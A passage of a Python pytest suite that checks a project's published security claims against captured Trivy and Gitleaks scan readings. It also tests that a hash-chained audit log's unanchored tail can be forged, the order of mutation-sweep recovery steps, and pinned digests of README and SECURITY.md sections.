        "SECURITY.md says none at MEDIUM, HIGH or CRITICAL and the reading "
        "holds %r -- the CI floor's own justification is now false"
        % reading["by_severity"])

    # 6. The two accepted findings are the two the reading holds. A third
    #    finding appearing, or one of these being silently fixed, must move
    #    the "accepted rather than fixed" section rather than sit unremarked.
    assert set(reading["by_id"]) == {"AWS-0017", "AWS-0089"}, (
        "the reading holds %r and SECURITY.md accepts AWS-0017 and AWS-0089"
        % sorted(reading["by_id"]))
    for rule in ("AWS-0017", "AWS-0089"):
        assert rule in security, (
            "%s is in the trivy reading and SECURITY.md no longer names it, "
            "so an accepted finding has stopped being disclosed" % rule)
    # The module each one is in. The reading records a target path per rule
    # and SECURITY.md names the same modules in prose; they are tied, so
    # `where.setdefault(...)` becoming `where[...] =`, first-wins to
    # last-wins, cannot move the published attribution unnoticed.
    for rule, module in (("AWS-0017", "network"), ("AWS-0089", "storage")):
        target = reading["targets"][rule]
        assert "modules/%s" % module in target, (
            "the reading puts %s in %r and SECURITY.md attributes it to "
            "terraform/modules/%s" % (rule, target, module))
        assert "terraform/modules/%s" % module in security, (
            "SECURITY.md no longer attributes %s to modules/%s" % (rule, module))


def test_the_scan_capture_refuses_rather_than_writing_a_reading_it_cannot_trust(tmp_path, monkeypatch):
    """capture_scan.py's main() is executed, and every refusal in it is pinned.

    The two reading tests exercise `image_digest`, `trivy_reading` and
    `gitleaks_reading`, the pure functions, and not `main()`. Deleting the "a
    tool that stamps its report must have stamped this one" guard would leave
    both gates green while the script wrote a reading from a hand-written file
    with no timestamp.

    A refusal that nothing exercises is a refusal that can be deleted. Each
    case below asserts BOTH the exit status AND that no reading was written,
    because a guard that returns 2 after writing the file has already done the
    damage the guard exists to prevent.
    """
    cap = _capture_scan()
    out = tmp_path / "security"
    monkeypatch.setattr(cap, "SECURITY", out)
    # ROOT too: main() prints the written path relative to it, so leaving it
    # pointed at the real repository raises and does not refuse, and a
    # traceback is the thing this script's refusals exist to avoid.
    monkeypatch.setattr(cap, "ROOT", tmp_path)

    def run(*argv):
        monkeypatch.setattr(cap.sys, "argv", ["capture_scan.py", *argv])
        return cap.main()

    written = lambda: sorted(q.name for q in out.glob("*.json")) if out.exists() else []

    assert run() == 2, "no arguments must be refused"
    assert run("trivy") == 2, "a tool with no report path must be refused"
    assert run("banana", str(tmp_path / "x.json")) == 2, "an unknown tool must be refused"
    assert run("trivy", str(tmp_path / "absent.json")) == 2, (
        "a missing report -- what a failed docker run leaves -- must be refused")

    truncated = tmp_path / "truncated.json"
    truncated.write_text('{"Results": [')
    assert run("trivy", str(truncated)) == 2, (
        "a truncated report -- what a docker run that died part-way leaves -- "
        "must be refused")

    # The stamp guard, since Trivy stamps its reports; a trivy-shaped file
    # with no CreatedAt is not the output of a trivy run, and recording it
    # would publish a reading with no date for a tool that has one.
    nostamp = tmp_path / "nostamp.json"
    nostamp.write_text('{"Results": [{"Target": "k8s/fleet.yaml", '
                       '"Class": "config"}]}')
    assert run("trivy", str(nostamp)) == 2, (
        "a trivy report with no CreatedAt was accepted, so the reading would "
        "carry no date for a tool that stamps every run")
    # A Trivy run that read no file is not a clean reading.
    unread = tmp_path / "unread.json"
    unread.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", "Results": []}')
    assert run("trivy", str(unread)) == 2, "a trivy run that read nothing was accepted"
    # A Trivy run of another scanner: a vulnerability scan's Results count no
    # misconfiguration.
    vulns = tmp_path / "vulns.json"
    vulns.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", '
                     '"Results": [{"Target": "requirements.txt", '
                     '"Class": "lang-pkgs"}]}')
    assert run("trivy", str(vulns)) == 2, "a trivy vulnerability scan was accepted"
    mixed = tmp_path / "mixed.json"
    mixed.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", '
                     '"Results": [{"Target": "main.tf", "Class": "config"}, '
                     '{"Target": "requirements.txt", "Class": "lang-pkgs"}]}')
    assert run("trivy", str(mixed)) == 2, "a trivy report mixing a config and a package result was accepted"
    # Valid JSON of another shape is refused by a message, not a traceback.
    for tool, body in (("trivy", "[]"), ("trivy", "null"),
                       ("gitleaks", "null"), ("gitleaks", "[1]"),
                       ("gitleaks", "[{}]"), ("gitleaks", "{}"),
                       ("gitleaks", '{"hello": 1}'),
                       ("gitleaks", '{"CreatedAt": "2020-01-02T03:04:05Z", '
                                    '"Results": [{"Class": "config"}]}')):
        shaped = tmp_path / "shape.json"
        shaped.write_text(body)
        if tool == "trivy":
            assert run(tool, str(shaped)) == 2, (tool, body)
            continue
        fine = tmp_path / "fine.json"
        fine.write_text("[]")
        # The bad report in either place, beside a valid one.
        assert run(tool, str(shaped), str(fine)) == 2, (tool, body)
        assert run(tool, str(fine), str(shaped)) == 2, (tool, body)
    assert written() == [], (
        "a refused capture still wrote %r" % (written(),))

    # A valid one is accepted, or every refusal above is satisfied by a
    # main() that refuses everything.
    good = tmp_path / "good.json"
    good.write_text('{"CreatedAt": "2020-01-02T03:04:05Z", '
                    '"Results": [{"Target": "k8s/fleet.yaml", '
                    '"Class": "config"}]}')
    assert run("trivy", str(good)) == 0, "a valid zero-finding report is a valid reading"
    assert written() == ["trivy_reading.json"], written()
    import json as _json
    assert _json.loads((out / "trivy_reading.json").read_text())["total"] == 0

    # Gitleaks is exempt by a fact about the tool, not by an exception: its
    # report is a bare list and carries no stamp, so an empty one is valid.
    empty = tmp_path / "gl.json"
    empty.write_text("[]")
    # Both passes or neither: one report is the history alone.
    assert run("gitleaks", str(empty)) == 2
    assert run("trivy", str(good), str(good)) == 2
    assert written() == ["trivy_reading.json"], written()
    assert run("gitleaks", str(empty), str(empty)) == 0
    assert "gitleaks_reading.json" in written()
    assert _json.loads((out / "gitleaks_reading.json").read_text())["passes"] \
        == {"history": 0, "working_tree": 0}


def test_the_published_gitleaks_reading_publishes_no_date_it_cannot_check():
    """The gitleaks reading is honest about what its tool does not record.

    Gitleaks stamps nothing. Its JSON report is a bare list of findings, and a
    clean tree makes it `[]`, with no timestamp, no version, no record that
    anything ran. Bandit's chain works because `generated_at` is the tool's
    own stamp and the capture copies it; there is no such field here, so a
    date in the gitleaks reading could only have been constructed by the
    capture script, which is the untethered sentence the whole chain exists to
    prevent.

    The absence is the assertion. This pins that the reading carries no date,
    that it says why, and that SECURITY.md claims none, which is a stronger
    guarantee than a date nobody can check, and the opposite of what a
    confident document would write.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    reading = json.loads(
        (root / "security" / "gitleaks_reading.json").read_text())
    cap = _capture_scan()
    scan = (root / "scripts" / "security_scan.sh").read_text()

    assert reading["image"] == cap.image_digest(scan, "GITLEAKS"), (
        "the reading was taken from %r and the scanner runs %r"
        % (reading["image"], cap.image_digest(scan, "GITLEAKS")))
    assert reading["generated_at"] is None, (
        "the gitleaks reading carries a date (%r) and gitleaks stamps none, "
        "so it was constructed rather than copied"
        % (reading["generated_at"],))
    assert reading.get("generated_at_absent_because"), (
        "the reading omits a date and does not say why, which reads as an "
        "oversight rather than as the deliberate refusal it is")

    # The capture script refuses to invent one. A no-op assertion on the file
    # above would pass against a script that had started constructing dates
    # and simply had not been re-run, so the behavior is exercised directly.
    built = cap.gitleaks_reading([], [], "img@sha256:abc")
    assert built["generated_at"] is None, (
        "capture_scan.py now constructs a gitleaks date: %r"
        % (built["generated_at"],))
    assert built["total"] == 0 and built["by_rule"] == {}

    # It counts real findings when there are any, so "0" is a measurement and
    # not the only number this code can produce. The empty report and a scanner
    # that never ran look identical, and SECURITY.md says so.
    some = cap.gitleaks_reading(
        [{"RuleID": "aws-access-token"}, {"RuleID": "aws-access-token"}],
        [{"RuleID": "generic-api-key"}], "img@sha256:abc")
    assert some["total"] == 3
    assert some["passes"] == {"history": 2, "working_tree": 1}
    assert some["by_rule"] == {"aws-access-token": 2, "generic-api-key": 1}

    # The published reading covers both passes, and the recipe that produces
    # it runs the two detect commands security_scan.sh runs.
    assert reading["passes"] == {"history": 0, "working_tree": 0}, reading
    body = "\n".join(l for l in scan.split("\n")
                     if not l.lstrip(" \t").startswith("#"))
    calls = re.findall(r'(docker run [^\n]*"\$GITLEAKS") \\\n\s*(detect[^\n]*)', body)
    runs = [d for _, d in calls]
    assert len(runs) == 2, runs
    # The recipe's docker line is the script's, with the checkout as $PWD and
    # the report directory mounted; its mask loop masks the same directories.
    prefixes = [c.replace('"$HERE:', '"$PWD:').replace(' "$GITLEAKS"', ' -v /tmp/out:/out "$GITLEAKS"')
                for c, _ in calls]
    masked = re.search(r"for d in ([^;\n]*); do", body).group(1)
    # The whole recipe, from the image lookup to the capture, is the script's
    # two passes and its mask loop with nothing between or after them.
    # The capture reads both reports from the directory the docker lines mount.
    mount = re.search(r"-v (\S+):/out ", prefixes[0]).group(1)
    expected = " ".join((
        "GITLEAKS=$(grep -oP '^GITLEAKS=\"\\K[^\"]+' scripts/security_scan.sh)",
        prefixes[0], runs[0], "--report-format json --report-path /out/gitleaks_history.json",
        'MASKS=(); for d in %s; do [ -d "$d" ] && MASKS+=(--tmpfs "/src/$d:ro"); done' % masked,
        prefixes[1], runs[1], "--report-format json --report-path /out/gitleaks_tree.json",
        "python3 scripts/capture_scan.py gitleaks %s/gitleaks_history.json" % mount,
        "%s/gitleaks_tree.json" % mount))
    for where, text in (("SECURITY.md", (root / "SECURITY.md").read_text()),
                        ("capture_scan.py", cap.__doc__)):
        flat = " ".join(text.replace("\\\n", " ").split())
        # Both counted inside the block: the assignment and the pattern it
        # greps; the loop's two and the docker line's one.
        assert flat.count("GITLEAKS=") == 2 and flat.count("MASKS") == 3, where
        start = flat.index("GITLEAKS=")
        tail = "%s/gitleaks_tree.json" % mount
        end = flat.index(tail, flat.index("capture_scan.py gitleaks", start)) + len(tail)
        assert flat[start:end] == expected, (where, flat[start:end], expected)

    assert reading["total"] == 0, (
        "the gitleaks reading holds %d finding(s); SECURITY.md says there are "
        "no leaks and README.md repeats it" % reading["total"])
    security = re.sub(r"\s+", " ", (root / "SECURITY.md").read_text())
    assert "Gitleaks reports no leaks" in security, (
        "SECURITY.md no longer states the gitleaks result")
    assert "NO DATE IS CLAIMED FOR GITLEAKS" in security, (
        "SECURITY.md no longer says it claims no gitleaks date, so nothing "
        "stops one being added that nothing could check")
    # The sentence is a claim and this checks the claim is True. Asserting
    # only that the words are present pins that the promise was made, not that
    # it was kept: a date added to the gitleaks paragraph satisfies the
    # substring and falsifies the document in the same edit. Scoped to text
    # that is about gitleaks, and not to a window of characters: a +/-400
    # character window would fail on trivy's own legitimate "STAMPED ... BY
    # TRIVY" one sentence earlier. A check that cannot tell whose date it
    # found would have to be switched off the first time it fired, which is
    # how checks die.
    result = re.search(r"Gitleaks reports no leaks[^.]*\.", security)
    assert result, "the gitleaks result sentence is gone"
    explain = re.search(r"GITLEAKS STAMPS NOTHING.*?(?=[A-Z]{4,} |$)", security)
    assert explain, "SECURITY.md no longer explains that gitleaks stamps nothing"
    for label, text in (("the result sentence", result.group(0)),
                        ("the gitleaks paragraph", explain.group(0))):
        stray = re.findall(r"\d{4}-\d{2}-\d{2}", text)
        assert not stray, (
            "a date appears in %s (%s). gitleaks stamps nothing, so a date "
            "there was constructed here and nothing can check it against the "
            "run." % (label, ", ".join(stray)))


# --- behaviors that could be deleted with the suite green ---------------
#
# Several tests below pin behavior that already exists and that could be
# deleted with the whole suite green: a call site nothing exercised, an
# order nothing observed, a guard probed only where it could not matter.

def test_the_newest_audit_entry_can_be_edited_and_only_an_anchor_catches_it():
    """The one entry a self-contained chain cannot protect.

    `registry/audit.py` does not claim an entry "cannot be removed or edited
    without breaking every hash after it". The last entry has no hash after
    it: edit its payload, recompute only its own `this`, and `verify()`
    returns (True, None). That is one field and one hash, far cheaper than
    the entry-by-entry rebuild README.md documents, and it becomes PERMANENT
    the moment anyone appends honestly afterwards, because `append` chains
    from whatever `this` it finds.

    Both halves are asserted. The bound, so the docstring cannot claim more;
    and the anchor, so the bound is not the end of the story.
    """
    log = AuditLog()
    log.append(0, "trainer", "register", {"version": "v1"})
    log.append(1, "release-manager", "approve", {"version": "v1"})
    log.append(2, "release-pipeline", "promote", {"version": "v1"})
    published_head = log.entries[-1]["this"]

    tail = log.entries[-1]
    tail["payload"] = {"version": "v-BACKDOOR"}
    tail["this"] = audit_hash(tail)

    # THE BOUND, stated as a test so the docstring cannot drift back.
    assert log.verify() == (True, None), (
        "an unanchored verify() now catches a tail edit; if that is a real "
        "improvement, this test and registry/audit.py's docstring both need "
        "to say so")
    # The anchor is the only check that can catch it.
    ok, bad = log.verify(expected_head=published_head)
    assert not ok and bad == 2, (
        "a head hash published before the edit did not catch it: %r"
        % ((ok, bad),))

    # It is permanent once anything honest lands on top.
    log.append(3, "incident-responder", "rollback", {"version": "v1"})
    assert log.verify() == (True, None)
    assert log.entries[2]["payload"] == {"version": "v-BACKDOOR"}, (
        "the forged entry did not survive, so this test no longer describes "
        "the attack it names")




def _narrowed_run(cfg):
    """Whether this run collects less than the whole suite: `-k`, `-m`,
    `--deselect`, `--ignore`, `--ignore-glob`, `--lf`, `--sw`, a node id, or
    a path that is neither tests/ nor a directory holding it."""
    tests_dir = pathlib.Path(__file__).resolve().parent
    paths = [(pathlib.Path(cfg.invocation_params.dir) / a).resolve()
             for a in cfg.args]
    return bool(getattr(cfg.option, "keyword", "")
                or getattr(cfg.option, "markexpr", "")
                or getattr(cfg.option, "deselect", None)
                or getattr(cfg.option, "ignore", None)
                or getattr(cfg.option, "ignore_glob", None)
                or getattr(cfg.option, "lf", False)
                or getattr(cfg.option, "stepwise", False)
                or any(path != tests_dir and path not in tests_dir.parents
                       for path in paths))


def test_a_run_of_one_file_is_narrowed_and_a_run_of_the_suite_is_not():
    """tests/, the repository root and no argument at all run the whole
    suite; one file, a node id, -k, -m, --deselect, --ignore, --ignore-glob,
    --lf and --sw do not."""
    import types
    tests_dir = pathlib.Path(__file__).resolve().parent
    root = tests_dir.parent

    def cfg(*args, **option):
        values = dict(keyword="", markexpr="", deselect=None, ignore=None,
                      ignore_glob=None, lf=False, stepwise=False)
        values.update(option)
        return types.SimpleNamespace(
            args=list(args), invocation_params=types.SimpleNamespace(dir=root),
            option=types.SimpleNamespace(**values))
    for whole in (cfg(), cfg("tests"), cfg("tests/"), cfg("."),
                  cfg(str(root)), cfg(str(tests_dir))):
        assert _narrowed_run(whole) is False, whole.args
    for part in (cfg("tests/test_experiments.py"),
                 cfg("tests/test_registry.py::test_x"),
                 cfg("tests", keyword="sweep"),
                 cfg("tests", markexpr="live"),
                 cfg("tests", deselect=["tests/test_x.py::t"]),
                 cfg("tests", ignore=["tests/test_registry.py"]),
                 cfg("tests", ignore_glob=["*registry*"]),
                 cfg("tests", lf=True), cfg("tests", stepwise=True)):
        assert _narrowed_run(part) is True, (part.args, vars(part.option))


def test_the_sample_run_pytest_count_is_the_count_this_suite_collects(request):
    """SAMPLE_RUN.md's test count is the count this suite collects.

    The capture's opening paragraph says "Nothing here is retyped and no
    number here was entered by hand", so the `N passed` line has to equal the
    number of tests collected. Counting `def test_` lines compares two
    different quantities, because pytest counts each parameterized case
    separately, and running pytest in a subprocess inside the suite would
    move this repository's own published bandit figures. The session itself
    knows the number. pytest hands every test its own session, and
    `session.testscollected` is exactly the figure the capture prints, with
    no subprocess, no new import, no counting of decorators.

    A narrowed run is skipped rather than failed. `-k`, `-m`, a node id or a
    path inside tests/, one file, say, collects fewer tests, and failing
    then would punish the normal way of running one test while you work on
    it. A path is whole when it is tests/ or a directory that holds it.
    """
    if _narrowed_run(request.config):
        pytest.skip("a narrowed run collects fewer tests; run the whole suite")
    root = pathlib.Path(__file__).resolve().parent.parent
    capture = (root / "SAMPLE_RUN.md").read_text()
    m = re.search(r"^(\d+) passed in ", capture, re.M)
    assert m, "SAMPLE_RUN.md no longer shows a pytest result line"
    assert int(m.group(1)) == request.session.testscollected, (
        "SAMPLE_RUN.md publishes %s passed and this suite collects %d -- the "
        "capture is of a different tree, and the file says nothing in it was "
        "entered by hand" % (m.group(1), request.session.testscollected))


def test_the_sweep_installs_its_recovery_before_the_mutant_reaches_disk(
        tmp_path, monkeypatch):
    """The order, watched as it happens; the sibling below can only see the
    end state.

    `test_the_sweep_installs_its_recovery_before_it_patches_anything` asserts
    from inside the patch window, which is after BOTH the record and the write
    have run, so it sees presence and never sequence. Moving the whole
    handler-install block to AFTER `p.write_text` leaves it green, and a
    SIGTERM in that gap leaves the mutant on disk with no handler to undo it.
    This one records whether the file was already mutated at the moment each
    recovery step ran. A constant cannot fake that and neither can a reorder:
    if the write happens first, every step reports a mutated file.
    """
    mod = _sweep_module()
    entry = dict(mod.MUTATIONS[0])
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")
    monkeypatch.setattr(mod, "purge_bytecode", lambda: None)

    order = []

    real_record = mod._record_mutation

    def recording(m, o):
        order.append(("record", target.read_text() != original))
        return real_record(m, o)

    real_signal = mod.signal.signal

    def installing(sig, handler):
        order.append(("handler", target.read_text() != original))
        return real_signal(sig, handler)

    monkeypatch.setattr(mod, "_record_mutation", recording)
    monkeypatch.setattr(mod.signal, "signal", installing)

    class _Runner:
        def run(self, *a, **k):
            class _R:
                returncode, stdout, stderr = 1, "1 failed", ""
            return _R()

    monkeypatch.setattr(mod, "subprocess", _Runner())
    mod.run_one(entry)

    assert order, "neither the sentinel nor the handler was installed at all"
    # The steps that happen before the mutant reaches disk are the claim.
    # `run_one` ALSO calls signal.signal in its `finally`, to put the previous
    # handlers back, and that happens while the file is still mutated because
    # `restore_target` runs after it. Asserting "no recovery step ever saw a
    # mutated file" would therefore fail on correct code. What has to be true
    # is that a record AND a handler are installed while the file is still
    # clean.
    first_mutated = next((i for i, (_s, m) in enumerate(order) if m),
                         len(order))
    before = [step for step, _ in order[:first_mutated]]
    assert "record" in before, (
        "the mutant reached disk before run_one recorded it; the steps that "
        "ran on a clean file were %r" % (before,))
    assert "handler" in before, (
        "the mutant reached disk before any restoring signal handler was "
        "installed, so a SIGTERM in that gap leaves it there with nothing to "
        "put it back; the steps that ran on a clean file were %r" % (before,))


def test_the_sweep_installs_its_recovery_before_it_patches_anything(tmp_path,
                                                                    monkeypatch):
    """The three call sites in `run_one` are exercised.

    The recovery mechanism's pieces are tested directly; this asserts that
    `run_one` records and that it installs the handler, so deleting any of
    the three call sites cannot leave the suite green, which would be a
    gate disabled while still printing its reassuring sentence.

    The assertions are made from inside the patch window, by a fake runner
    standing where pytest would be: that is the only moment at which the
    sentinel and the handler are observable.
    """
    mod = _sweep_module()
    entry = dict(mod.MUTATIONS[0])
    original = (pathlib.Path(__file__).resolve().parent.parent
                / entry["file"]).read_text()
    target = tmp_path / entry["file"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(original)
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    monkeypatch.setattr(mod, "SENTINEL", tmp_path / ".mutation-sweep-mutating")
    monkeypatch.setattr(mod, "purge_bytecode", lambda: None)

    seen = {}

    class _Runner:
        def run(self, *a, **k):
            seen["mutated"] = target.read_text() != original
            seen["sentinel"] = mod.SENTINEL.exists()
            seen["names_the_file"] = (
                mod.SENTINEL.exists()
                and entry["file"] in mod.SENTINEL.read_text())
            seen["handler"] = signal.getsignal(signal.SIGTERM)

            class _R:
                returncode, stdout, stderr = 1, "1 failed", ""
            return _R()

    monkeypatch.setattr(mod, "subprocess", _Runner())
    mod.run_one(entry)

    assert seen["mutated"], "run_one never applied the patch"
    assert seen["sentinel"], (
        "run_one patched a tracked module without recording a sentinel, so a "
        "kill would leave the mutant with nothing naming it")
    assert seen["names_the_file"], "the sentinel does not name the patched file"
    assert callable(seen["handler"]) and seen["handler"] not in (
        signal.SIG_DFL, signal.SIG_IGN), (
        "run_one did not install a restoring SIGTERM handler, so a signal "
        "would leave the mutant on disk: %r" % (seen["handler"],))
    # It put everything back.
    assert target.read_text() == original
    assert not mod.SENTINEL.exists()
    assert signal.getsignal(signal.SIGTERM) is not seen["handler"], (
        "the previous SIGTERM disposition was not restored")


def test_the_file_kind_check_fails_on_an_image_a_data_file_or_a_result_of_another_kind(tmp_path):
    """The check behind SECURITY.md's "Nothing else" and "no images, no recorded
    sensor data" fails on an image, a CSV, a binary, a non-JSON file in
    results/, a .txt or .md that is not one of the top-level documents, image
    bytes under a source suffix, a LICENSE or .gitignore below the top level, a
    .json outside results/ and security/, a non-.pyc file in __pycache__ and a
    symlinked folder, and passes the same tree without them."""
    assert _files_of_a_kind_the_tree_does_not_hold() == []
    png = b"\x89PNG\r\n\x1a\n" + bytes(range(256))
    for rel, body in (("generator/frames.png", b"x\n"), ("generator/recorded_sensor_data.csv", b"a,b\n"),
                      ("trainer/weights.npy", b"x\n"), ("results/m1_rollback.yaml", b"x: 1\n"),
                      ("experiments/notes.txt", b"x\n"), ("generator/frames.py", png),
                      ("docs.md", b"x\n"), ("generator/notes.md", b"x\n"), ("sensor_log.txt", b"a,b\n"),
                      ("generator/LICENSE", b"x\n"), ("fleet/.gitignore", b"x\n"),
                      ("generator/recorded_sensor_data.json", b"[]\n"),
                      ("generator/__pycache__/frames.png", b"x\n"),
                      (".selfcheck-mutating/frames.png", b"x\n")):
        tree = tmp_path / rel.replace("/", "_")
        (tree / rel).parent.mkdir(parents=True)
        (tree / rel).write_bytes(body)
        (tree / "README.md").write_text("x\n")
        assert _files_of_a_kind_the_tree_does_not_hold(tree) == [rel], rel
        assert not _the_tree_holds_only_source_tests_results_and_infrastructure(tree), rel
        (tree / rel).unlink()
        assert _the_tree_holds_only_source_tests_results_and_infrastructure(tree), rel
    linked = tmp_path / "linked"
    (linked / "generator").mkdir(parents=True)
    (linked / "generator" / "corpus").symlink_to(tmp_path / "outside", target_is_directory=True)
    assert _files_of_a_kind_the_tree_does_not_hold(linked) == ["generator/corpus"]


def test_the_m7_latency_check_fails_on_a_link_with_a_latency_of_its_own():
    """The check behind README's "every link has the same latency" fails when
    the latency map takes its value from the region, from a table, or from an
    expression, and when M7 builds no Network or two."""
    source = (_ROOT / "experiments" / "m7_regions.py").read_text()
    call = "Network(net_seed, {r: latency for r in regions}, loss)"
    assert source.count(call) == 1 and _m7_gives_every_link_one_latency(source)
    for label, changed in (
            ("the region's own", call.replace("{r: latency for r in regions}", "{r: r for r in regions}")),
            ("a table", call.replace("{r: latency for r in regions}", "{r: lat[r] for r in regions}")),
            ("an expression", call.replace("{r: latency for r in regions}",
                                           "{r: latency + len(r) for r in regions}")),
            ("a fixed map", call.replace("{r: latency for r in regions}", "{'r0': latency}")),
            ("none", "None"), ("two", call + "\n    Network(1, {}, 0)")):
        assert not _m7_gives_every_link_one_latency(source.replace(call, changed)), label


def _sections_by_heading(text):
    """{"## heading": [its lines]} for a Markdown text, the lines above the
    first "## " heading keyed ""."""
    sections, key = {"": []}, ""
    for line in text.splitlines():
        if line.startswith("## "):
            key = line.strip()
            sections[key] = []
        sections[key].append(line)
    return sections


def _readme_section_digests(text=None):
    """{"## heading": SHA-256} for each section of README.md (the text above the
    first heading keyed ""), over its whitespace-normalized text with every
    figure scripts/check_readme_numbers.py derives replaced by one marker, so a
    derived figure moving with results/ leaves the digest alone and any edit
    to a word of the section moves it (whitespace alone does not)."""
    mod = _load_script("check_readme_numbers")
    text = (_ROOT / "README.md").read_text() if text is None else text
    sections = _sections_by_heading(text)
    anchors = [(anchor, str(value)) for _label, value, anchor in mod.figures()]
    digests = {}
    for key, lines in sections.items():
        body = " ".join(" ".join(lines).split())
        for anchor, value in anchors:
            body = re.sub(anchor.replace("{}", "(?:" + re.escape(value) + ")"),
                          lambda m: m.group(0).replace(value, "\N{SECTION SIGN}"), body)
        digests[key] = hashlib.sha256(body.encode()).hexdigest()
    return digests


_README_SECTION_SHA256 = {
    '':
        '32199a261384d966fdb3b8e041c692121330097f6db018a91c14e0811c108c2c',
    '## Verify this in about ten minutes':
        '89aa67ab6ab94fcb5e8f76b446efb63b69fc951181147a60a83fec397f5fe5ed',
    '## The one-sentence result':
        '0901770551310edf13ce7f74523bb377384ab44c2eb14270be9d504022a6ec0d',
    '## The question':
        'f5fc1b9ea397bd1f78e209d00512148ac9c70592b78d2430351516cc6e2ab057',
    '## The workload, and its honest limit':
        '2684e289cb57aaa0153f19993ebc6c61890966a287065661383a550edd1b7e19',
    '## M1. The rollback window':
        '510100823c78ddb7a1cd3b516503c201b395acd05f99188e86f9f8d2707f5dca',
    '## The poll interval, the knob the headline answers to':
        '0249ee6f28f20be7b33f78ab9c826163ad65765bcb0ec558427d58887c09d4d4',
    '## M2. What the monitor catches, and what it costs':
        'cd3645f502aefdb6d7f39cb8608a69f745edacef303a53d0d044585aa3d2d309',
    '## M3. Whether the lineage record can detect its own rot':
        '262eb45a43dbfd9049e72cd90bd00aa58061e2b34f3d5be37054b2bae0731352',
    '## M4. Rebuilding a model from its record':
        'e24b6aa692fb1fcf0c4d59ea067505821be59aa53e43f98688360db3ab700cbf',
    '## M5. The paths that reach a robot':
        '5ec6137114f1a55db31024ce676d3411909163c3a6643c4fd3a7f3dce9c5648c',
    '## M6. What a staged rollout buys, and at what size':
        '5cb438494ffdd7deb1f71dbc68d959f72e1645338b2d691b57e534bf3d7d1e6a',
    '## M7. The rollback window across regions':
        'e6a43e312045e3bb9fb3ef7379d21a07232ad1390a4707ee95de89fc51a0d338',
    '## Predictions, and how they did':
        'cbed7b67619b1cdb6bfbbbd5460b90da19845cc46e45cd3b2bf809709d0b01ef',
    '## What has been run, and what has not':
        '138af34fbb136ca62dffbf4c104b3e03208241bdbae267973a565985d408fcba',
    '## Running it':
        'cc3c245ee2d26bdd7016a1c5d088bd1975bce219def7fca487a7bd0c39928cf9',
    '## Claims backed by tests':
        'f8cc850affa5f1e308716001fb63d0485453ff94a0cef5318b726a9ec9d9eef7',
    '## Related repositories':
        '8e8728fe75d0fcca678d520146f311f1b31ad49db7f2d64e58a29f4e81ac3a81',
    '## License':
        '150a5c47725fa4c2f92002d0d3b4f3d03cbcaea78bae1a981c2deb8cf7ae6878',
}


def _readme_sections_off_their_pins(digests, pins):
    """The sections whose digest is not their pin, a section with no pin and
    a pin with no section included."""
    return sorted(k for k in set(digests) | set(pins) if digests.get(k) != pins.get(k))


def test_each_readme_section_is_pinned_with_its_derived_figures_masked():
    """Each README section's text, its derived figures masked, matches its
    pinned SHA-256, so an edit to a figure the checker does not derive, or to
    any other word, fails until the pin is taken again; a derived figure that
    moves does not, and a section added or removed fails."""
    text = (_ROOT / "README.md").read_text()
    base = _readme_section_digests(text)
    assert _readme_sections_off_their_pins(base, _README_SECTION_SHA256) == [], (
        "README sections changed: read their figures and take the pins in _README_SECTION_SHA256 again")
    altered = dict(_README_SECTION_SHA256, **{"## M1. The rollback window": "0" * 64})
    assert _readme_sections_off_their_pins(base, altered) == ["## M1. The rollback window"]
    assert _readme_sections_off_their_pins(base, dict(_README_SECTION_SHA256, extra="0" * 64)) == ["extra"]
    prose = "360 rather than 240 because detect"
    assert text.count(prose) == 1
    moved = _readme_section_digests(text.replace(prose, "361 rather than 240 because detect"))
    assert [k for k in base if base[k] != moved.get(k)] == ["## M1. The rollback window"]
    derived = "for each of %d edits" % len(_load_script("mutation_suite").MUTATIONS)
    assert text.count(derived) == 1
    assert _readme_section_digests(text.replace(derived, "for each of 1 edits")) != base, (
        "a derived figure set to a wrong value is masked only where the deriver anchors its true value")
    assert set(_readme_section_digests(text + "\n## Another\n")) - set(base) == {"## Another"}


def _security_section_digests(text=None):
    """{"## heading": SHA-256} for each section of SECURITY.md (the text above
    the first heading keyed ""), over its whitespace-normalized text with the
    digits of each figure the bandit capture rewrites (_BANDIT_REWRITTEN)
    replaced by one marker, so any other edit to a word or a figure moves the
    digest."""
    text = (_ROOT / "SECURITY.md").read_text() if text is None else text
    sections = _sections_by_heading(text)
    digests = {}
    for key, lines in sections.items():
        body = " ".join(" ".join(lines).split())
        for pattern in _BANDIT_REWRITTEN:
            body = re.sub(pattern, lambda m: re.sub(r"\d+", "#", m.group(0)), body)
        digests[key] = hashlib.sha256(body.encode()).hexdigest()
    return digests


#: The SECURITY.md figures the bandit capture rewrites whenever the tree's
#: size changes: its totals and its stamps. The bandit tests hold each one.
_BANDIT_REWRITTEN = (
    r"Bandit reports \d+ findings, all low, none medium and none high\. \d+ are B101,",
    r"The other \d+ are not asserts\.",
    r"\d{4}-\d\d-\d\dT\d\d:\d\d:\d\dZ is \d\d:\d\d Central on \d{4}-\d\d-\d\d\.",
    r"STAMPED \d{4}-\d\d-\d\d BY BANDIT",
)


_SECURITY_SECTION_SHA256 = {
    '':
        '92d3467084cc5c7914570d061b4c97662cc19635213be71824294274974de424',
    '## What is in this repository':
        '36dbb4bdbe374644e4c293d598738ec9d67ed7e245e84b4a2760fc4988d50cc7',
    '## Credentials':
        'a16312a8a1eaa12ff1eafb49bab8b0c5372428ea9c8f5efbff7247ff63979e47',
    '## The deliberately over-permissive IAM role':
        '3e0ae573b03637ce80f2b9ae675001b789564e48f74f24e08c516aca00a9dc55',
    '## Static scanning, and what it found':
        '853178a8c1141c5473d83a6852e73399d3d8901c9f95de20466a2a8eff12c7ba',
    '## Pinning, and what it is for':
        '56a7af9db435662dc91bf4fa75973f6001281716f913e097d4276a4ef8fb6819',
    '## Reporting':
        'c9d9f6a50ddf461e4ad3169bd9d57d6c3e289cd90731df42227f885777274a38',
}


def test_each_security_section_is_pinned_with_its_bandit_figures_masked():
    """Each SECURITY.md section's text matches a pinned SHA-256, so a changed
    word or figure fails until the pin is taken again, a figure the bandit
    capture rewrites does not (the bandit tests hold it), and a section added or
